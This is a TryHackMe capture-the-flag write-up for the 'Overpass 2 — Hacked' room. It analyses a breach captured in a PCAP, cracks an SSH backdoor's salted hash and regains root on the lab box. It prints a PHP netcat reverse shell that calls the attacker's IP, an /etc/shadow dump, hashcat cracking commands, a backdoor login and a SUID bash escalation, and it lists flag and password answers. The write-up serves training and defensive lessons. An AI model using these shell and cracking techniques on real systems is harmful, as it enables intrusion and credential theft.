---
title: "Overpass 2 — Hacked — Writeup"
platform: TryHackMe
difficulty: Easy
date: 2026-12-04
tags: [TryHackMe, Linux, PCAP Analysis, Wireshark, Forensics, Reverse Shell, Hash Cracking, Hashcat, SSH Backdoor, Persistence, Privilege Escalation]
---

# Overpass 2 — Hacked

> **TL;DR** — Overpass has been hacked, and the room hands me the aftermath to work through. I start on the blue-team side, reconstructing the breach from a PCAP: an unauthenticated upload page accepts a PHP reverse shell, the attacker drops to a user account, plants an SSH backdoor, and dumps the system password hashes. Next I read the backdoor's source to see how it authenticates — a hardcoded hash and salt — and crack the hash the attacker fed it to recover its password. Finally I go red team, reusing that same backdoor to get back onto the box, grab the web flag, and escalate to root through a leftover SUID bash.

---

## 1. Forensics — Analyzing the PCAP

In this first phase, I'm not the attacker. Instead, my task is to analyze what happened during the attack. A PCAP file is provided in order to have a better understanding of how the hacker managed to breach our production server.
My first objective is to find out what the URL of the page the attacker used to upload their payload was.
Since I know this upload has been performed over the HTTP protocol, I'd better filter the capture using the *http* filter. And the 4th packet gives me the answer:

```
4	0.000326676	192.168.170.145	192.168.170.159	HTTP	484	GET /development/ HTTP/1.1 
```

For the next task, I'd like to explain how an upload usually works. When a file is uploaded through a form, a POST request is made by the browser and that request has a *body* that carries the file itself and a few other fields. The client packs the file and the other fields into separate parts, which are *labeled* according to the MIME standard (a convention for labeling and bundling these parts) and, if a PHP script is uploaded, this specific part gets the *application/x-php* label. Wireshark unbundles the POST request sent and the MIME Multipart Media Encapsulation node contains each part of the unbundled body along with its corresponding label.
With that out of the way, let me answer the next question: *What payload did the attacker use to gain access?*

![alt text](image.png)

The fourteenth packet is my next stop. The info column shows a POST to */upload.php*, so it's clearly where I need to investigate.
```
14	7.915992166	192.168.170.145	192.168.170.159	HTTP	1026	POST /development/upload.php HTTP/1.1  (application/x-php)
```
![alt text](image-2.png)

As I already mentioned, the **MIME Multipart Media Encapsulation** node is where Wireshark displays the upload's body. Inside this node, the *application/x-php* is where the payload lives. By clicking on it I can find a *mkfifo reverse shell*:
```
0000   3c 3f 70 68 70 20 65 78 65 63 28 22 72 6d 20 2f   <?php exec("rm /
0010   74 6d 70 2f 66 3b 6d 6b 66 69 66 6f 20 2f 74 6d   tmp/f;mkfifo /tm
0020   70 2f 66 3b 63 61 74 20 2f 74 6d 70 2f 66 7c 2f   p/f;cat /tmp/f|/
0030   62 69 6e 2f 73 68 20 2d 69 20 32 3e 26 31 7c 6e   bin/sh -i 2>&1|n
0040   63 20 31 39 32 2e 31 36 38 2e 31 37 30 2e 31 34   c 192.168.170.14
0050   35 20 34 32 34 32 20 3e 2f 74 6d 70 2f 66 22 29   5 4242 >/tmp/f")
0060   3f 3e 0a                                          ?>.
```
```
<?php exec("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.170.145 4242 >/tmp/f")?>
```
A *reverse shell* "calls" the attacker but, in order to do that, the attacker needs a *listener* (like *netcat*) that opens a port from which they can listen. The 192.168.170.145 address is the attacker's IP and the port 4242 is the port the attacker opened on their listener. So basically this PHP script runs an *sh process* on the victim's machine which runs the commands typed on the attacker's terminal.

Next question: *What password did the attacker use to privesc?*

Now the attacker had a foothold on our server and I know they're talking through port 4242. Let me filter the packets with:
```
tcp.port == 4242
```
This way, I can inspect only the traffic from and to that specific port. This is the reverse shell channel where the conversation between attacker's and victim's machines takes place: following its stream allows me to reconstruct what they both did. To do that, I right click on any of the filtered packets and select *Follow --> TCP Stream*. The whole conversation on port 4242 shows up. This part is what I'm interested in:

```bash
[...]

su james
Password: 
whenevernoteartinstant

[...]
```
As soon as the attacker landed on our server, they checked for UID, GID and Groups, spawned a TTY shell and switched user with *su james* using james' password, **`whenevernoteartinstant`** (visible in the stream above).

For the next question:
*How did the attacker establish persistence?*
I still need to go through the TCP stream. This part:

```bash
james@overpass-production:~$ 
git clone https://github.com/NinjaJc01/ssh-backdoor


<git clone https://github.com/NinjaJc01/ssh-backdoor
Cloning into 'ssh-backdoor'...
remote: Enumerating objects: 18, done.        
[...]
Unpacking objects: 100% (18/18)   
Unpacking objects: 100% (18/18), done.
james@overpass-production:~$ 
```
Why did this catch my eye? Well a *backdoor* is a usually secret method to bypass a proper authentication process and allows an attacker to establish a persistent way to access the victim's machine.
So, how did the attacker establish persistence? Cloning a backdoor from the GitHub repo https://github.com/NinjaJc01/ssh-backdoor and using it.

While */etc/passwd* is usually readable even by non-root users, */etc/shadow* should always be readable only by root. However, right before the attacker cloned the backdoor, they dumped the password hashes from the */etc/shadow* file because *james* has *sudo privileges* and can read that file.
```bash
james@overpass-production:~$ 
sudo cat /etc/shadow

sudo cat /etc/shadow
[...]
james:$6$7GS5e.yv$HqIH5MthpGWpczr3MnwDHlED8gbVSHt7ma8yxzBM8LuBReDV5e1Pu/VuRskugt1Ckul/SKGX.5PyMpzAYo3Cg/:18464:0:99999:7:::
paradox:$6$oRXQu43X$WaAj3Z/4sEPV1mJdHsyJkIZm1rjjnNxrY5c8GElJIjG7u36xSgMGwKA2woDIFudtyqY37YCyukiHJPhi4IU7H0:18464:0:99999:7:::
szymex:$6$B.EnuXiO$f/u00HosZIO3UQCEJplazoQtH8WJjSX/ooBjwmYfEOTcqCAlMjeFIgYWqR5Aj2vsfRyf6x1wXxKitcPUjcXlX/:18464:0:99999:7:::
bee:$6$.SqHrp6z$B4rWPi0Hkj0gbQMFujz1KHVs9VrSFu7AU9CxWrZV7GzH05tYPL1xRzUJlFHbyp0K9TAeY1M6niFseB9VLBWSo0:18464:0:99999:7:::
muirland:$6$SWybS8o2$9diveQinxy8PJQnGQQWbTNKeb2AiSp.i8KznuAjYbqI3q04Rf5hjHPer3weiC.2MrOj2o1Sw/fd2cu0kC6dUP.:18464:0:99999:7:::
james@overpass-production:~$ 
```
 I know they're all *sha512crypt* because of the $6$ at the beginning of each hash. I use **Hashcat** to crack these hashes with the *fasttrack* wordlist. The *-m* flag along with 1800 as value specifies what hash type the tool will crack - 1800 is for *sha512crypt $6$, SHA512 (Unix)* (refer to https://hashcat.net/wiki/doku.php?id=example_hashes). The *-a* flag determines the type of the attack: 0 is for a *straight* attack, which means it uses a wordlist to find a match.
```bash
└─$ hashcat -m 1800 -a 0 hash_dump.txt /usr/share/wordlists/fasttrack.txt
hashcat (v7.1.2) starting

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
[...]
$6$oRXQu43X$WaAj3Z/4sEPV1mJdHsyJkIZm1rjjnNxrY5c8GElJIjG7u36xSgMGwKA2woDIFudtyqY37YCyukiHJPhi4IU7H0:secuirty3
$6$SWybS8o2$9diveQinxy8PJQnGQQWbTNKeb2AiSp.i8KznuAjYbqI3q04Rf5hjHPer3weiC.2MrOj2o1Sw/fd2cu0kC6dUP.:1qaz2wsx
$6$B.EnuXiO$f/u00HosZIO3UQCEJplazoQtH8WJjSX/ooBjwmYfEOTcqCAlMjeFIgYWqR5Aj2vsfRyf6x1wXxKitcPUjcXlX/:abcd123
$6$.SqHrp6z$B4rWPi0Hkj0gbQMFujz1KHVs9VrSFu7AU9CxWrZV7GzH05tYPL1xRzUJlFHbyp0K9TAeY1M6niFseB9VLBWSo0:secret12
[...]
Hash.Mode........: 1800 (sha512crypt $6$, SHA512 (Unix))
Hash.Target......: hash_dump.txt
[...]
```
Four of them can be cracked; James' hash can't be cracked but that's not a problem since I already knew his password, as I previously answered.

---

## 2. Research — Analyzing the Backdoor Code

Time for Task 2: *"Now that you've found the code for the backdoor, it's time to analyse it."*

Let me clone it.
```bash
┌──(kali㉿kali)-[~/THM/Overpass]
└─$ git clone https://github.com/NinjaJc01/ssh-backdoor                           
Cloning into 'ssh-backdoor'...
remote: Enumerating objects: 18, done.
remote: Counting objects: 100% (18/18), done.
remote: Compressing objects: 100% (15/15), done.
remote: Total 18 (delta 4), reused 9 (delta 1), pack-reused 0 (from 0)
Receiving objects: 100% (18/18), 3.14 MiB | 3.69 MiB/s, done.
Resolving deltas: 100% (4/4), done.                                                                                                                                  
```
The first question for Task 2 is to find the default hash for the backdoor, so let me inspect *main.go* which is, as the filename suggests, the core of the tool.
```bash
└─$ cat main.go 
package main

import (
        "crypto/sha512"
        "fmt"
        "io"
        "io/ioutil"
        "log"
        "net"
        "os/exec"

        "github.com/creack/pty"
        "github.com/gliderlabs/ssh"
        "github.com/integrii/flaggy"
        gossh "golang.org/x/crypto/ssh"
        "golang.org/x/crypto/ssh/terminal"
)

var hash string = "bdd04d9bb7621687f5df9001f5098eb22bf19eac4c2c30b6f23efed4d24807277d0f8bfccb9e77659103d78c56e66d2d7d8391dfc885d0e9b68acd01fc2170e3"

func main() {
        var (
[...]
func passwordHandler(_ ssh.Context, password string) bool {
        return verifyPass(hash, "1c362db832f3f864c8c2fe05f2002a05", password)
}
```
*var hash string =* shows me the answer.

Then, I need to look for a hardcoded salt for the backdoor. A salt is a random string of characters added to a password (or data in general) before hashing to prevent attacks that use rainbow tables or dictionaries of precomputed hashes. Besides, it's also very useful to protect passwords that occur more than once in a database. Luckily, I don't have to look very far:
```go
        return verifyPass(hash, "1c362db832f3f864c8c2fe05f2002a05", password)
```
is on the bottom of the same script where I previously found the hash and *1c362db832f3f864c8c2fe05f2002a05* is the default hardcoded salt.

For the third question, I need to go back to Wireshark and the room suggests: "Reading the code, the -a or --hash flag can be used to supply a hash at runtime." Let me get back on the TCP Stream. On the bottom:

```bash 
james@overpass-production:~/ssh-backdoor$ 
ssh-keygen

ssh-keygen
Generating public/private rsa key pair.
Enter file in which to save the key (/home/james/.ssh/id_rsa): 
id_rsa

id_rsa
Enter passphrase (empty for no passphrase): 

[...]
+----[SHA256]-----+
james@overpass-production:~/ssh-backdoor$ 
chmod +x backdoor

chmod +x backdoor
james@overpass-production:~/ssh-backdoor$ 
./backdoor -a 6d05358f090eea56a238af02e47d44ee5489d234810ef6240280857ec69712a3e5e370b8a41899d0196ade16c0d54327c5654019292cbfe0b5e98ad1fec71bed


<9d0196ade16c0d54327c5654019292cbfe0b5e98ad1fec71bed
SSH - 2020/07/21 20:36:56 Started SSH backdoor on 0.0.0.0:2222
```

They generated an RSA key pair called *id_rsa* and this was saved in the same path where the attacker currently was. After that, they made *backdoor* executable and then they ran it with *-a* flag followed by a hash (last line).

Let me crack it but I need to remember that a salt is involved. Because of that, the salt hardcoded in the *main.go* file must be appended at the end of the hash separated from it by a colon, like this:

```
6d05358f090eea56a238af02e47d44ee5489d234810ef6240280857ec69712a3e5e370b8a41899d0196ade16c0d54327c5654019292cbfe0b5e98ad1fec71bed:1c362db832f3f864c8c2fe05f2002a05
```
I save it in a text file and feed it to *Hashcat*, now with 1710 mode (*sha512($pass.$salt)*):
```bash
└─$ hashcat -m 1710 -a 0 hash.txt /usr/share/wordlists/rockyou.txt
hashcat (v7.1.2) starting

OpenCL API (OpenCL 3.0 PoCL 7.1+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 21.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
[...]
* Keyspace..: 14344385

6d05358f090eea56a238af02e47d44ee5489d234810ef6240280857ec69712a3e5e370b8a41899d0196ade16c0d54327c5654019292cbfe0b5e98ad1fec71bed:1c362db832f3f864c8c2fe05f2002a05:november16
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 1710 (sha512($pass.$salt))
[...]

```
And now I have the password: **`november16`**.

---

## 3. Attack — Getting Back In

Task 3 of this room requires you to take back control of the Overpass production server and the first thing they ask is to check for the website and how the attacker defaced it. Let me take a look:
![alt text](image-3.png)

**H4ck3d by CooctusClan** and a suggestion *Secure your servers!* were left by the attacker.

I've gathered a good amount of information during my investigation so I'm quite confident I can hack my way back in and retrieve the user flag with little effort. My first instinct is to try directly with SSH using *whenevernoteartinstant* as password:

```bash
└─$ ssh james@10.67.186.191    
The authenticity of host '10.67.186.191 (10.67.186.191)' can't be established.
ED25519 key fingerprint is: SHA256:M+alDmfQ9SPk8CLKIRe6QQD9sNcr/ptoDNbQLZDzIqs
This host key is known by the following other names/addresses:
    ~/.ssh/known_hosts:24: [hashed name]
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '10.67.186.191' (ED25519) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
james@10.67.186.191's password: 
Permission denied, please try again.
```

But this can't work and the reason is twofold: the last line in the TCP stream shows that the backdoor (a forged SSH) listens on port 2222, not the regular 22; secondly, the password *whenevernoteartinstant* is useless there. However, I have the backdoor key (*november16*) and I know the port from which the backdoor serves. Moreover, the last line inside *main.go*
```go
        return verifyPass(hash, "1c362db832f3f864c8c2fe05f2002a05", password)
```
shows that the backdoor doesn't check for a specific name: I could have used any name I wanted in the following command and I'd be James anyway. Then why James? No reason, really.
Thus the right command is:

```bash
└─$ ssh james@10.67.186.191 -p 2222 -oHostKeyAlgorithms=+ssh-rsa  
The authenticity of host '[10.67.186.191]:2222 ([10.67.186.191]:2222)' can't be established.
RSA key fingerprint is: SHA256:z0OyQNW5sa3rr6mR7yDMo1avzRRPcapaYwOxjttuZ58
This host key is known by the following other names/addresses:
    ~/.ssh/known_hosts:25: [hashed name]
Are you sure you want to continue connecting (yes/no/[fingerprint])? yes
Warning: Permanently added '[10.67.186.191]:2222' (RSA) to the list of known hosts.
** WARNING: connection is not using a post-quantum key exchange algorithm.
** This session may be vulnerable to "store now, decrypt later" attacks.
** The server may need to be upgraded. See https://openssh.com/pq.html
james@10.67.186.191's password: 
To run a command as administrator (user "root"), use "sudo <command>".
See "man sudo_root" for details.

james@overpass-production:/home/james/ssh-backdoor$ 
```
[Note: if you get no matching host key type, modern OpenSSH disables the old ssh-rsa algorithm by default; add -oHostKeyAlgorithms=+ssh-rsa]

I gain a foothold on our server. Let me grab the first flag:

```bash
james@overpass-production:/home/james/ssh-backdoor$ cd ..
james@overpass-production:/home/james$ ls
ssh-backdoor  user.txt  www
james@overpass-production:/home/james$ cat user.txt
thm{d119b4fa8c497ddb0525f7ad200e6567}
```

I can't do *sudo* here because James' password (*whenevernoteartinstant*) doesn't work anymore, hence privilege escalation has to be found in some misconfiguration. First step is system enumeration: crontab jobs, capabilities, SUID/SGID binaries, command history and so on. While doing this, a peculiar SUID binary stands out:
```bash
james@overpass-production:/home/james$ find / -type f -a \( -perm -u+s -o -perm -g+s \) -exec ls -l {} \; 2> /dev/null
-rwsr-xr-x 1 root root 44528 Mar 22  2019 /usr/bin/chsh
[...]
-rwxr-sr-x 1 root shadow 34816 Feb 27  2019 /sbin/unix_chkpwd
-rwxr-sr-x 1 root shadow 34816 Feb 27  2019 /sbin/pam_extrausers_chkpwd
-rwsr-sr-x 1 root root 1113504 Jul 22  2020 /home/james/.suid_bash
```
*/home/james/.suid_bash* is weird. Let me check it:
```bash
james@overpass-production:/home/james$ ls -la .suid_bash
-rwsr-sr-x 1 root root 1113504 Jul 22  2020 .suid_bash
```
This binary has the SUID bit which means it runs with owner's privileges but this is a bash copy and bash automatically discards those privileges when it starts. However, *-p* flag prevents it and forces bash to keep owner's privileges with no password required.
```bash
james@overpass-production:/home/james$ ./.suid_bash -p
.suid_bash-4.4# id
uid=1000(james) gid=1000(james) euid=0(root) egid=0(root) groups=0(root),4(adm),24(cdrom),27(sudo),30(dip),46(plugdev),108(lxd),1000(james)
```
This line shows that while we're in fact *james* (uid=1000(james)), this process is running with root privileges (euid=0(root)). All I have to do now is to grab root's flag
```bash
.suid_bash-4.4# cat /root/root.txt
thm{d53b2684f169360bb9606c333873144d}
.suid_bash-4.4# 
```

---

## 4. What Overpass Got Wrong

| Failure | Where it shows in the room | How it should have been prevented |
|---|---|---|
| Dev upload endpoint reachable without auth | PCAP shows attacker performing a GET request to /development/. No auth visible in the capture. | Development endpoints shouldn't be in production. If that isn't possible, require authentication on the server for development and/or sensitive endpoints. |
| Upload validates the client-supplied label, not the file content | The capture shows the attacker uploading a malicious payload to /development/upload.php. | For images, decode and re-encode accepted images, then store only the re-encoded output; check the file's signature (magic bytes). Beware though: the magic-bytes check can be bypassed with polyglots |
| Uploaded files execute as PHP inside the web root | Packet 27 in the PCAP file shows a GET /development/uploads/payload.php followed by a reverse shell on port 4242 | Store uploads outside the web root; if they must stay in the web root: disable script execution in the upload folder and save them under server-generated non-executable extensions |

---

## 5. Recap

### Task 1 — Forensics

- **What was the URL of the page they used to upload a reverse shell?**
  `/development/`
- **What payload did the attacker use to gain access?**
  `<?php exec("rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 192.168.170.145 4242 >/tmp/f")?>`
- **What password did the attacker use to privesc?**
  `whenevernoteartinstant`
- **How did the attacker establish persistence?**
  `https://github.com/NinjaJc01/ssh-backdoor`

### Task 2 — Research

- **What's the default hash for the backdoor?**
  `bdd04d9bb7621687f5df9001f5098eb22bf19eac4c2c30b6f23efed4d24807277d0f8bfccb9e77659103d78c56e66d2d7d8391dfc885d0e9b68acd01fc2170e3`
- **What's the hardcoded salt for the backdoor?**
  `1c362db832f3f864c8c2fe05f2002a05`
- **What was the hash that the attacker used? - go back to the PCAP for this!**
  `6d05358f090eea56a238af02e47d44ee5489d234810ef6240280857ec69712a3e5e370b8a41899d0196ade16c0d54327c5654019292cbfe0b5e98ad1fec71bed`
- **Crack the hash using rockyou and a cracking tool of your choice. What's the password?**
  `november16`

### Task 3 — Attack

- **The attacker defaced the website. What message did they leave as a heading?**
  H4ck3d by CooctusClan
- **What's the user flag?**
  `thm{d119b4fa8c497ddb0525f7ad200e6567}`
- **What's the root flag?**
  `thm{d53b2684f169360bb9606c333873144d}`

---

## 6. Riferimenti

- Room: https://tryhackme.com/room/overpass2hacked
- Hashcat: https://hashcat.net/hashcat/
- Wireshark: https://www.wireshark.org/